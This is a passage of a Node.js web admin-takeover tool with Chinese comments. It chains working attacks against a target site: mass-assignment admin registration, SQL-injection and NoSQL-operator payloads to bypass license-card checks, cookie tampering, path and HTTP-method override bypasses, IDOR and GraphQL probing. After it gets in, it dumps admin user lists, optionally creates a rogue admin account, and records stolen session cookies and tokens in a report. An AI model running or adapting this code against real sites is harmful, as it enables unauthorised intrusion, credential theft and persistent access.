      { username: user, password: pass, roles: ["admin"], permissions: ["*"], level: 999 },
      { username: user, password: pass, isAdmin: "true", admin: "true", role: "administrator", status: 1, active: true }
    ];
    for (const payload of payloads) {
      tried += 1;
      const r = await req(ep, { method: "POST", headers: { "content-type": "application/json", "user-agent": "Mozilla/5.0" }, body: JSON.stringify(payload) });
      if (r.status >= 200 && r.status < 300 || r.status === 201) {
        // login with created user
        for (const lep of [...new Set([...report.discovered.loginEndpoints.filter((x) => /\/api\//i.test(x)), ...LOGIN_HINTS.filter((x) => /\/api\//i.test(x) || x === "/login").map((x) => TARGET + x)])].slice(0, 8)) {
          tried += 1;
          const a = await attemptCred(lep, payload.username || payload.user, pass, "json");
          if (a.ok) { addFinding({ type: "mass-assignment-register-admin", severity: "critical", url: ep, loginUrl: lep, roleField: Object.keys(payload).filter((k) => /role|admin|level|perm/i.test(k)), status: r.status, adminCheck: a.admin.path }); report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "mass-assignment-register", username: payload.username, password: pass }; report.adminAccess = true; report.steps.massAssignment = { tried, endpoint: ep }; return { ok: true, via: "mass-assignment-register" }; }
        }
      }
    }
  }
  report.steps.massAssignment = { tried };
  return { ok: false };
}

// ---------- 6. after admin: dump admin APIs, optional create admin ----------
function authHeaders() {
  const h = { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36" };
  if (report.session?.cookies) h.cookie = cookieHeader(report.session.cookies);
  if (report.session?.token) h.authorization = "Bearer " + report.session.token;
  return h;
}
async function postExploit() {
  if (!report.adminAccess || !report.session) return;
  const dump = { endpoints: [], users: [], evidence: [] };
  const paths = ["/api/admin/users", "/api/v1/admin/users", "/api/v2/admin/users", "/api/admin", "/admin/users", "/api/users", "/api/v1/users", "/api/admin/dashboard", "/api/admin/config", "/admin", "/admin/dashboard"];
  for (const p of paths) {
    const r = await req(TARGET + p, { headers: authHeaders() });
    if (r.status >= 200 && r.status < 300 && (adminLike(r) || r.json)) {
      const item = { path: p, status: r.status, contentType: r.headers.get("content-type") || "", length: (r.text || "").length, preview: (r.text || "").slice(0, 500) };
      dump.endpoints.push(item);
      if (r.json) { const arr = Array.isArray(r.json) ? r.json : (r.json.users || r.json.data?.users || r.json.items || r.json.data || []); if (Array.isArray(arr)) dump.users = arr.slice(0, 20).map((u) => typeof u === "object" ? { id: u.id ?? u.uid, username: u.username ?? u.name ?? u.email, role: u.role ?? u.roleName ?? u.isAdmin ?? undefined } : u); }
      if (/flag|admin|token|secret|password|user/i.test(r.text || "")) dump.evidence.push({ path: p, snippet: (r.text || "").slice(0, 300) });
    }
  }
  report.dump = dump;
  if (CREATE_ADMIN) {
    const u = "root" + Math.floor(Math.random() * 9000 + 1000), p = "P@ss" + Math.floor(Math.random() * 900000 + 100000) + "!";
    for (const ep of ["/api/admin/users", "/api/v1/admin/users", "/api/admin/user", "/admin/users"]) {
      for (const payload of [{ username: u, password: p, role: "admin", isAdmin: true }, { name: u, pass: p, role: "administrator", admin: true }]) {
        const r = await req(TARGET + ep, { method: "POST", headers: { ...authHeaders(), "content-type": "application/json" }, body: JSON.stringify(payload) });
        if ((r.status >= 200 && r.status < 300) || r.status === 201) { addFinding({ type: "admin-created", severity: "critical", url: TARGET + ep, username: u, password: p, status: r.status, evidence: (r.text || "").slice(0, 200) }); report.createdAdmin = { username: u, password: p, endpoint: ep }; break; }
      }
      if (report.createdAdmin) break;
    }
  }
}

// ---------- 5.2 卡密/授权登录绕过（无账号密码场景） ----------
async function tryCardBypass() {
  const discoveredEps = [...new Set([...(report.discovered.cardEndpoints || []), ...(report.discovered.cardForms || []).map((f) => f.action).filter(Boolean)])].map((p) => new URL(p, TARGET).href);
  const defaultEps = ["/api/card/verify", "/api/card/verify", "/api/card/activate", "/api/card/redeem", "/api/license/verify", "/api/license/activate", "/api/activate", "/api/redeem", "/api/vip/verify", "/api/cdkey/verify", "/api/auth/card", "/api/card-login", "/api/login/card", "/api/card", "/api/verify-card"].map((p) => TARGET + p);
  const endpoints = [...new Set([...discoveredEps, ...defaultEps])].slice(0, discoveredEps.length ? 8 : 10);
  const fieldCandidates = [...new Set([...(report.discovered.cardFields || []), ...(report.discovered.cardForms || []).flatMap((f) => f.cardFields || []), "card", "cardKey", "cardNo", "license", "licenseKey", "serial", "cdkey", "redeemCode", "code", "key"])].slice(0, 10);
  const hard = [...(report.discovered.hardcodedCards || []), "TEST-0000-0000-0000", "0000-0000-0000-0000", "VIP-8888-8888-8888", "ADMIN-8888-8888-8888", "AAAA-AAAA-AAAA-AAAA", "1111-1111-1111-1111", "admin", "888888", "123456"];
  const makeFields = (val, extra = {}) => { const o = {}; for (const f of fieldCandidates) o[f] = val; return { ...o, ...extra }; };
  const stats = { endpoints: endpoints.length, fields: fieldCandidates.length, hardcoded: (report.discovered.hardcodedCards || []).length, tried: 0, massAssign: 0, sqli: 0, nosql: 0, emptyOrDefault: 0, hardcodedHit: 0 };
  const ua = { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36", "accept": "application/json, text/plain, */*" };
  async function submit(ep, payload, kind = "json") {
    stats.tried += 1;
    let r;
    if (kind === "form") {
      const flat = {}; for (const [k, v] of Object.entries(payload)) flat[k] = typeof v === "object" ? JSON.stringify(v) : String(v);
      r = await req(ep, { method: "POST", headers: { ...ua, "content-type": "application/x-www-form-urlencoded" }, body: formURLEncoded(flat) });
    } else if (kind === "put" || kind === "patch" || kind === "get") {
      if (kind === "get") r = await req(ep + (ep.includes("?") ? "&" : "?") + formURLEncoded(Object.fromEntries(Object.entries(payload).map(([k, v]) => [k, typeof v === "object" ? JSON.stringify(v) : String(v)]))), { method: "GET", headers: ua });
      else r = await req(ep, { method: kind.toUpperCase(), headers: { ...ua, "content-type": "application/json" }, body: JSON.stringify(payload) });
    } else {
      r = await req(ep, { method: "POST", headers: { ...ua, "content-type": "application/json" }, body: JSON.stringify(payload) });
    }
    if (!r || r.status === 0) return null;
    const sess = collectSession(r);
    const hasSession = (sess.cookies || []).length > 0 || !!sess.token;
    const successHint = looksLoggedIn(r) || /("(?:success|ok|valid|vip|activated)"\s*:\s*true|"role"\s*:\s*"admin"|"isAdmin"\s*:\s*true|"is_admin"\s*:\s*1|激活成功|验证成功|授权成功|卡密正确)/i.test(r.text || "");
    if (!hasSession && !successHint) return null;
    let admin = { ok: false };
    if (hasSession) admin = await isAdminWithCookies(sess.cookies, sess.token);
    if (!admin.ok) {
      const chk = await probePathsWithHeaders(authHeadersFrom(mergeCookies(BASE_COOKIE, sess.cookies), sess.token || BASE_TOKEN), ["/admin", "/admin/dashboard", "/api/admin", "/api/admin/users", "/api/v1/admin/users", "/admin/users", "/api/me", "/api/auth/me", "/api/current-user", "/api/user/profile"]);
      if (chk.ok) admin = chk;
    }
    if (admin.ok) {
      const nc = mergeCookies(BASE_COOKIE, sess.cookies); const nt = sess.token || BASE_TOKEN;
      return { ok: true, r, admin, cookies: nc, token: nt };
    }
    if (hasSession) { report.cardSessionCandidate = { cookies: sess.cookies, token: sess.token, url: ep, status: r.status }; }
    return null;
  }
  async function accept(ep, payload, kind, type, meta = {}) {
    const a = await submit(ep, payload, kind);
    if (!a) return null;
    addFinding({ type, severity: "critical", url: ep, method: kind === "form" ? "POST(form)" : kind.toUpperCase(), payload: meta.payloadShown || payload, status: a.r.status, cookies: (a.cookies || "").slice(0, 140), adminCheck: a.admin.path, evidence: (a.r.text || "").slice(0, 260) });
    report.session = { cookies: a.cookies, token: a.token, via: type, payload: meta.payloadShown || payload, endpoint: ep };
    report.adminAccess = true; report.steps.cardBypass = stats;
    return { ok: true, via: type, endpoint: ep };
  }
  // A. 硬编码/默认真实卡（页面 JS 提取优先）
  for (const ep of endpoints) {
    for (const c of hard) {
      stats.emptyOrDefault += 1;
      const res = await accept(ep, makeFields(c), "json", "card-hardcoded-or-default", { payloadShown: { field: fieldCandidates[0] || "card", value: c } });
      if (res) { return res; }
    }
  }
  // B. 空值/通配/默认 flag 绕过（不传卡密 + VIP/admin 字段）
  const flagPayloads = [
    { isVip: true, vip: true, role: "admin", isAdmin: true, is_admin: 1, admin: true, level: 999, expireAt: 9999999999999, status: 1, permissions: ["*"] },
    { isVip: true, vip: true, role: "admin", isAdmin: true },
    { role: "admin", isAdmin: true, is_admin: 1, admin: true, level: 999, status: 1 },
    { isVip: true, cardType: "forever", days: 36500, count: 999, limit: 999, expireAt: 9999999999999 },
    { success: true, valid: true, ok: true, isVip: true, role: "admin", admin: true },
    { data: { isVip: true, role: "admin", isAdmin: true }, isVip: true, role: "admin" },
  ];
  const emptyVals = ["", null, 0, true, "*", "admin", "undefined", "null", "-1"];
  for (const ep of endpoints.slice(0, 6)) {
    for (const val of emptyVals) {
      stats.emptyOrDefault += 1;
      const res = await accept(ep, makeFields(val), "json", "card-empty-wildcard-bypass", { payloadShown: { field: fieldCandidates[0] || "card", value: val } });
      if (res) return res;
    }
    for (const flags of flagPayloads) {
      for (const baseVal of ["", "INVALID-CARD-0000-0000", "TEST-0000-0000-0000"]) {
        stats.massAssign += 1;
        const payload = { ...makeFields(baseVal), ...flags };
        const res = await accept(ep, payload, "json", "card-mass-assignment-admin", { payloadShown: { card: baseVal, ...flags } });
        if (res) return res;
      }
    }
    // form / method / content-type variants on first 2 endpoints
    if (ep === endpoints[0] || ep === endpoints[1]) {
      for (const [kind, flags] of [["form", flagPayloads[0]], ["put", flagPayloads[1]], ["patch", flagPayloads[2]], ["get", flagPayloads[3]]]) {
        stats.massAssign += 1;
        const payload = { ...makeFields("INVALID-CARD-0000-0000"), ...flags };
        const res = await accept(ep, payload, kind, "card-mass-" + kind + "-admin", { payloadShown: payload });
        if (res) return res;
      }
    }
  }
  // C. SQLi 卡密绕过
  const sqliVals = ["' OR '1'='1' -- -", "' OR 1=1#", "admin' -- -", "admin'#", "' OR 1=1 LIMIT 1-- -", "\" OR \"1\"=\"1", "') OR ('1'='1", "1' or '1'='1", "' or 1=1-- -", "' OR 'x'='x"];
  for (const ep of endpoints.slice(0, 8)) {
    for (const val of sqliVals) {
      stats.sqli += 1;
      const res = await accept(ep, makeFields(val), "json", "card-sqli-bypass-admin", { payloadShown: { field: fieldCandidates[0] || "card", value: val } });
      if (res) return res;
    }
  }
  // 表单通道 SQLi（前 2 个端点）
  for (const ep of endpoints.slice(0, 2)) {
    for (const val of sqliVals.slice(0, 5)) {
      stats.sqli += 1;
      const res = await accept(ep, makeFields(val), "form", "card-sqli-form-bypass-admin", { payloadShown: { field: fieldCandidates[0] || "card", value: val } });
      if (res) return res;
    }
  }
  // D. NoSQL 卡密绕过
  const nosqlVals = [{ "$ne": null }, { "$gt": "" }, { "$regex": ".*" }, { "$ne": "invalid" }, { "$exists": false }, { "$size": 1 }];
  for (const ep of endpoints.slice(0, 8)) {
    for (const val of nosqlVals) {
      stats.nosql += 1;
      const payload = {}; for (const f of fieldCandidates) payload[f] = val; Object.assign(payload, { isVip: true, role: "admin", isAdmin: true });
      const res = await accept(ep, payload, "json", "card-nosql-bypass-admin", { payloadShown: payload });
      if (res) return res;
    }
  }
  report.steps.cardBypass = stats;
  return { ok: false };
}

// ---------- 5.5 低权限会话越权 / 提权矩阵（BFLA / cookie tamper / mass assignment / path&method bypass / IDOR / GraphQL） ----------
function authHeadersFrom(cookies, token) {
  const h = { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36" };
  if (cookies) h.cookie = cookieHeader(cookies);
  if (token) h.authorization = "Bearer " + token;
  return h;
}
function b64urlEncode(obj) { return Buffer.from(JSON.stringify(obj)).toString("base64").replace(/=/g, "").replace(/\+/g, "-").replace(/\//g, "_"); }
function decodeCookieJson(v) {
  const tryDecode = (str) => { try { const norm = str.replace(/-/g, "+").replace(/_/g, "/"); const pad = norm + "=".repeat((4 - norm.length % 4) % 4); const j = JSON.parse(Buffer.from(pad, "base64").toString("utf8")); return j && typeof j === "object" ? j : null; } catch { return null; } };
  let raw = v; try { raw = decodeURIComponent(v); } catch {}
  return tryDecode(raw) || tryDecode(v);
}
async function probePathsWithHeaders(headers, paths) {
  for (const p of paths) { const r = await req(TARGET + p, { headers }); if (adminLike(r)) return { ok: true, path: p, status: r.status, snippet: r.text.slice(0, 300) }; }
  return { ok: false };
}
const ADMIN_PROBE_PATHS = ["/api/admin/users", "/api/v1/admin/users", "/admin/users", "/api/admin", "/admin", "/admin/dashboard", "/api/admin/dashboard", "/api/admin/config", "/api/v1/admin/config", "/admin/settings", "/api/users"];
async function tryPrivEsc() {
  if (!BASE_COOKIE && !BASE_TOKEN) { report.steps.privEsc = { skipped: "no baseline low-priv cookie/token (pass --cookie/--token)" }; return { ok: false }; }
  const baseCookies = BASE_COOKIE || ""; const baseToken = BASE_TOKEN || "";
  const hbase = authHeadersFrom(baseCookies, baseToken);
  const stats = { tried: 0, cookieTamper: 0, massAssign: 0, bfla: 0, pathBypass: 0, methodBypass: 0, idor: 0, graphql: 0 };
  // A. 低权限直接访问管理 API（BFLA）+ 路径归一化/方法覆盖
  for (const p of ADMIN_PROBE_PATHS) {
    stats.tried += 1; const r = await req(TARGET + p, { headers: hbase });
    if (adminLike(r)) { addFinding({ type: "bfla-lowpriv-admin", severity: "critical", url: TARGET + p, status: r.status, evidence: r.text.slice(0, 260) }); report.session = { cookies: baseCookies, token: baseToken, via: "bfla-lowpriv:" + p }; report.adminAccess = true; stats.bfla += 1; report.steps.privEsc = stats; return { ok: true, via: "bfla-lowpriv" }; }
  }
  // path normalization variants
  const pathVariants = [];
  for (const p of ["/api/admin/users", "/admin/users", "/api/admin", "/admin"]) { pathVariants.push(p + "/", p + "/.", p + "/..;/", p.replace("/admin", "//admin"), p.replace("/admin", "/Admin"), p.replace("/api/", "/api//"), p.replace("/admin", "/admin%2f..%2fadmin"), p + "?x=1"); }
  for (const p of [...new Set(pathVariants)]) {
    stats.tried += 1; stats.pathBypass += 1; const r = await req(TARGET + p, { headers: hbase });
    if (adminLike(r)) { addFinding({ type: "path-normalization-bypass-admin", severity: "critical", url: TARGET + p, status: r.status, evidence: r.text.slice(0, 260) }); report.session = { cookies: baseCookies, token: baseToken, via: "path-bypass:" + p }; report.adminAccess = true; report.steps.privEsc = stats; return { ok: true, via: "path-bypass" }; }
  }
  // method override / alternate verbs
  for (const p of ["/api/admin/users", "/admin/users", "/api/admin", "/admin"]) {
    for (const method of ["POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"]) {
      stats.tried += 1; stats.methodBypass += 1;
      const r = await req(TARGET + p, { method, headers: { ...hbase, "content-type": "application/json", "X-HTTP-Method-Override": "GET", "X-Method-Override": "GET", "X-Original-Method": "GET", "X-Rewrite-Method": "GET" }, body: method === "GET" || method === "HEAD" ? undefined : "{}" });
      if (adminLike(r)) { addFinding({ type: "method-override-bypass-admin", severity: "critical", url: TARGET + p, method, status: r.status, evidence: r.text.slice(0, 260) }); report.session = { cookies: baseCookies, token: baseToken, via: "method-bypass:" + method + ":" + p }; report.adminAccess = true; report.steps.privEsc = stats; return { ok: true, via: "method-bypass" }; }
    }
  }
  // B. Cookie 篡改：base64/base64url JSON 字段改写 + 追加角色 cookie
  const cookieParts = baseCookies.split(/;\s*/).filter(Boolean).map((kv) => { const i = kv.indexOf("="); return i > 0 ? [kv.slice(0, i), kv.slice(i + 1)] : [kv, ""]; });
  const tamperedSets = [];
  for (const [name, val] of cookieParts) {
    const obj = decodeCookieJson(val); if (!obj) continue;
    const base = { ...obj };
    const variants = [
      { ...base, role: "admin", isAdmin: true, is_admin: 1, admin: true },
      { ...base, role: "administrator", roles: ["admin"], permissions: ["*"] },
      { ...base, user: "admin", username: "admin", sub: "admin", uid: 1, userId: 1, id: 1, role: "admin" },
      { ...base, level: 999, tier: "admin", user_type: "admin", type: "admin", is_superuser: true, superuser: true },
    ];
    for (const v of variants) {
      const encoded = val.includes("-") || val.includes("_") ? b64urlEncode(v) : Buffer.from(JSON.stringify(v)).toString("base64");
      const others = cookieParts.filter(([n]) => n !== name).map(([n, x]) => `${n}=${x}`).join("; ");
      tamperedSets.push((others ? others + "; " : "") + `${name}=${encoded}`);
    }
  }
  const plainTamper = ["role=admin", "isAdmin=true", "is_admin=1", "admin=1", "admin=true", "user_level=999", "level=999", "tier=admin", "uid=1", "user=admin", "username=admin", "user_type=admin", "is_superuser=true", "superuser=1"];
  for (const extra of plainTamper) tamperedSets.push((baseCookies ? baseCookies + "; " : "") + extra);
  for (const c of [...new Set(tamperedSets)].slice(0, 40)) {
    const h = authHeadersFrom(c, baseToken); stats.tried += 1; stats.cookieTamper += 1;
    const res = await probePathsWithHeaders(h, ["/api/admin/users", "/api/admin", "/admin", "/admin/dashboard", "/api/admin/dashboard", "/api/me", "/api/auth/me"]);
    if (res.ok) { addFinding({ type: "cookie-tamper-admin", severity: "critical", url: TARGET + res.path, cookie: c.slice(0, 200), status: res.status, adminCheck: res.path, evidence: res.snippet }); report.session = { cookies: c, token: baseToken, via: "cookie-tamper" }; report.adminAccess = true; report.steps.privEsc = stats; return { ok: true, via: "cookie-tamper" }; }
  }
  // C. 自身资料 mass assignment 提权
  const massPayloads = [
    { role: "admin", isAdmin: true, is_admin: 1, admin: 1 },
    { role: "administrator", roles: ["admin"], permissions: ["*"], level: 999 },
    { role: "admin", isAdmin: true, admin: true, superuser: true, is_superuser: true, user_type: "admin", tier: "admin", status: 1 },
    { user: { role: "admin", isAdmin: true, is_admin: 1, admin: true }, role: "admin" },
    { data: { role: "admin", isAdmin: true }, role: "admin" },
  ];
  const profileEndpoints = ["/api/users/me", "/api/profile", "/api/user/profile", "/api/v1/users/me", "/api/me", "/api/account", "/api/user/update", "/api/auth/profile", "/api/v1/profile", "/api/users/1", "/api/v1/users/1", "/api/user", "/api/profile/update", "/api/v1/me"];
  for (const ep of profileEndpoints) {
    for (const method of ["PATCH", "PUT", "POST"]) {
      for (const payload of massPayloads) {
        stats.tried += 1; stats.massAssign += 1;
        const r = await req(TARGET + ep, { method, headers: { ...hbase, "content-type": "application/json" }, body: JSON.stringify(payload) });
        if (r.status >= 200 && r.status < 300) {
          const sess = collectSession(r); const nc = mergeCookies(baseCookies, sess.cookies); const nt = sess.token || baseToken;
          const chk = await probePathsWithHeaders(authHeadersFrom(nc, nt), ["/api/admin/users", "/api/admin", "/admin", "/admin/dashboard", "/api/admin/dashboard", "/api/auth/me", "/api/me"]);
          if (chk.ok) { addFinding({ type: "mass-assignment-profile-admin", severity: "critical", url: TARGET + ep, method, payload, status: r.status, adminCheck: chk.path, evidence: chk.snippet }); report.session = { cookies: nc, token: nt, via: "mass-assignment-profile", payload }; report.adminAccess = true; report.steps.privEsc = stats; return { ok: true, via: "mass-assignment-profile" }; }
        }
      }
    }
  }
  // D. IDOR / BOLA：低权限读取他人/管理员对象及管理对象
  for (const base of ["/api/users/", "/api/v1/users/", "/api/user/", "/api/admin/users/", "/api/v1/admin/users/", "/api/profile/", "/api/orders/", "/api/v1/orders/", "/api/accounts/", "/api/documents/"]) {
    for (const id of [1, 2, 3, 0, "me"]) {
      stats.tried += 1; stats.idor += 1;
      const r = await req(TARGET + base + id, { headers: hbase });
      if (r.status >= 200 && r.status < 300 && r.json && typeof r.json === "object") {
        const s = JSON.stringify(r.json);
        if (/"(?:role|isAdmin|is_admin|email|password|token|api_key)"\s*:\s*"(?:admin|true|1|[^"]+@[^"]+|[^"]{6,})"/i.test(s) || (Array.isArray(r.json) && r.json.length)) {
          addFinding({ type: "idor-admin-data", severity: "high", url: TARGET + base + id, status: r.status, evidence: s.slice(0, 240) });
          stats.idorLeak = (stats.idorLeak || 0) + 1;
        }
      }
    }
  }
  // E. GraphQL：introspection + 低权限读取管理查询 / 创建管理员 mutation
  for (const ep of ["/graphql", "/api/graphql", "/v1/graphql", "/query"]) {
    stats.tried += 1; stats.graphql += 1;
    const intro = await req(TARGET + ep, { method: "POST", headers: { ...hbase, "content-type": "application/json" }, body: JSON.stringify({ query: "{__schema{queryType{name} mutationType{name} types{name fields{name}}}}" }) });
    if (intro.status === 200 && intro.json && intro.json.data) {
      const s = JSON.stringify(intro.json).slice(0, 4000);
      const adminFields = [...s.matchAll(/"name":"([^"]*(?:admin|user|role|permission|token|flag)[^"]*)"/gi)].map((m) => m[1]).slice(0, 20);
      if (adminFields.length) {
        for (const q of ["{users{id username role email}}", "{adminUsers{id username role}}", "{allUsers{id username role}}", "{me{id username role isAdmin}}"]) {
          const r = await req(TARGET + ep, { method: "POST", headers: { ...hbase, "content-type": "application/json" }, body: JSON.stringify({ query: q }) });
          if (r.status === 200 && r.json && r.json.data && !JSON.stringify(r.json).match(/errors/i) && /(role|username|admin|email)/i.test(JSON.stringify(r.json))) {
            addFinding({ type: "graphql-admin-access", severity: "critical", url: TARGET + ep, query: q, fields: adminFields, status: r.status, evidence: JSON.stringify(r.json).slice(0, 260) });
            report.session = { cookies: baseCookies, token: baseToken, via: "graphql-query" }; report.adminAccess = true; report.steps.privEsc = stats; return { ok: true, via: "graphql-admin-access" };
          }
        }
      }
    }
  }
  report.steps.privEsc = stats;
  return { ok: false };
}

// ---------- run chain ----------
await recon();
if (!report.adminAccess) await tryUnauthAndBypass();
if (!report.adminAccess) await tryCardBypass();
if (!report.adminAccess && (BASE_COOKIE || BASE_TOKEN)) await tryPrivEsc();
if (!report.adminAccess) await tryLogin();
if (!report.adminAccess) await tryJwt();
if (!report.adminAccess) await tryMassAssignment();
if (report.adminAccess) await postExploit();
report.durationMs = Date.now() - started;
report.summary = { adminAccess: report.adminAccess, via: report.session?.via || null, findings: findings.map((f) => f.type), dumpEndpoints: (report.dump?.endpoints || []).length, users: (report.dump?.users || []).length, privilegeEscalation: report.steps.privEsc || null, cardBypass: report.steps.cardBypass || null };
try { writeFileSync(OUT, JSON.stringify(report, null, 2), "utf8"); } catch (e) { report.errors.push({ writeOut: String(e.message || e) }); }
try {
  const md = [`# Web Admin Takeover Report`, ``, `- Target: ${TARGET}`, `- Time: ${report.startedAt} (${report.durationMs} ms)`, `- **adminAccess: ${report.adminAccess}**`, `- via: ${report.session?.via || "none"}`, `- session cookies: \`${(report.session?.cookies || "").slice(0, 160)}\``, `- token: \`${(report.session?.token || "").slice(0, 80)}\``, ``, `## Discovered`, ...report.discovered.paths.map((x) => `- ${x.path} → ${x.status}${x.adminLike ? " [admin-like]" : ""}${x.loginForm ? " [login-form]" : ""}`), ``, `## Login endpoints`, ...report.discovered.loginEndpoints.map((x) => `- ${x}`), ``, `## Findings`, ...findings.map((f) => `- **${f.type}** (${f.severity}) ${f.url || ""} ${f.username ? "user=" + f.username : ""} ${f.password ? "pass=" + f.password : ""} ${f.payload ? "payload=" + JSON.stringify(f.payload) : ""}`), ``, `## Admin dump`, ...(report.dump?.endpoints || []).map((x) => `- ${x.path} → ${x.status} (${x.length} bytes)`), ``, `## Users`, ...(report.dump?.users || []).map((u) => `- ${JSON.stringify(u)}`), ``, `## Steps`, "```json", JSON.stringify(report.steps, null, 2), "```"].join("\n");
  writeFileSync(MD, md, "utf8");
} catch (e) { report.errors.push({ writeMd: String(e.message || e) }); }
if (JSON_MODE) console.log(JSON.stringify(report, null, 2));
else console.log(JSON.stringify({ ok: report.adminAccess, target: TARGET, adminAccess: report.adminAccess, via: report.session?.via || null, findings: report.summary.findings, session: report.session ? { cookies: report.session.cookies?.slice(0, 160), token: report.session.token ? report.session.token.slice(0, 80) + "..." : "" } : null, users: (report.dump?.users || []).slice(0, 5), out: OUT, md: MD }, null, 2));
process.exit(report.adminAccess ? 0 : 1);
